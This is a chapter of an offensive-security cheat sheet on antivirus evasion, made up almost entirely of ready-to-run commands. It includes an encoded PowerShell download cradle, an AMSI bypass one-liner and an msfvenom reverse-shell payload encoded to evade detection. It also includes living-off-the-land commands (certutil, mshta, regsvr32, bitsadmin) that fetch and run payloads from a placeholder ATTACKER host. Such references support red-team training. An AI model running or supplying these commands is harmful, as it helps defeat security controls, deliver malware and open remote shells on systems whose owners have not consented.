# 16 — Antivirus Evasion

[← Back to index](README.md)

## 16.1 Basic AV Evasion Techniques

```bash
# Encoded PowerShell (basic — often bypasses basic AV)
payload='IEX(New-Object Net.WebClient).DownloadString("http://ATTACKER/shell.ps1")'
echo -n $payload | iconv -t utf-16le | base64 -w 0
# powershell -enc BASE64STRING
```

```powershell
# Invoke-Obfuscation (PowerShell obfuscation)
Import-Module Invoke-Obfuscation
Invoke-Obfuscation

# AMSI bypass (PowerShell Antimalware Scan Interface)
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)

# Shellcode via process injection (C#/PowerShell)
# Load shellcode into legitimate process memory
```

```bash
# Custom EXE packer / encoder
msfvenom -p windows/x64/shell_reverse_tcp LHOST=ATTACKER LPORT=4444 -f raw | \
    msfvenom --platform windows -a x64 -e x64/xor_dynamic -i 10 -f exe -o encoded.exe
```

## 16.2 Living off the Land (LOLBins)

```powershell
# Download with certutil
certutil -urlcache -split -f http://ATTACKER/payload.exe C:\Temp\payload.exe

# Execute with mshta
mshta http://ATTACKER/payload.hta

# Execute via regsvr32
regsvr32 /s /n /u /i:http://ATTACKER/payload.sct scrobj.dll

# WMI execution
wmic process call create 'C:\Temp\payload.exe'

# bitsadmin download
bitsadmin /transfer job http://ATTACKER/file.exe C:\Temp\file.exe
```

---

[← Prev: 15 — Metasploit Framework](16-metasploit-framework.md) | [Next: 17 — Looting Checklist →](17-looting-checklist.md)
